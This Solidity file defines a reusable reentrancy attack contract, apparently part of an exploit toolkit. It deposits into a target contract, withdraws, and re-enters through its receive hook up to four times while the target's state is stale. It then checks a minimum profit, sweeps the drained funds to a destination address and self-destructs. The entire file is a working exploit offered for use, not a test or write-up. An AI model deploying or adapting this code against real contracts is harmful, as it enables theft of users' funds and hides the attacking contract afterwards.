// SPDX-License-Identifier: MIT
pragma solidity >=0.8.19;

import {AttackBase} from "../AttackBase.sol";

/// @notice Reentrancy template. Calls a target function that sends value (or a
/// callback token) before updating state; the receive hook re-enters.
/// Params: abi.encode(address target, bytes depositCall, bytes withdrawCall, uint256 minProfit)
contract ReentrancyAttack is AttackBase {
    address private _target;
    bytes private _withdrawCall;
    uint256 private _depth;
    uint256 private _maxDepth;

    constructor(address payable owner_, address payable destination_)
        AttackBase(owner_, destination_)
    {}

    function run(bytes calldata params) external payable onlyOwner {
        (address target, bytes memory depositCall, bytes memory withdrawCall, uint256 minProfit) =
            abi.decode(params, (address, bytes, bytes, uint256));
        _target = target;
        _withdrawCall = withdrawCall;
        _maxDepth = 4;
        _depth = 0;

        uint256 before = address(this).balance + _balance(address(0));
        if (depositCall.length > 0) {
            _callValue(target, depositCall, msg.value);
        }
        _call(target, withdrawCall);

        uint256 profit = address(this).balance;
        _enforceProfit(profit, minProfit);
        _sweep(address(0));
        _destroy();
    }

    receive() external payable override {
        if (_depth < _maxDepth && _target != address(0)) {
            _depth += 1;
            // re-enter while the target's state is still stale
            (bool ok, ) = _target.call(_withdrawCall);
            ok;
        }
    }
}
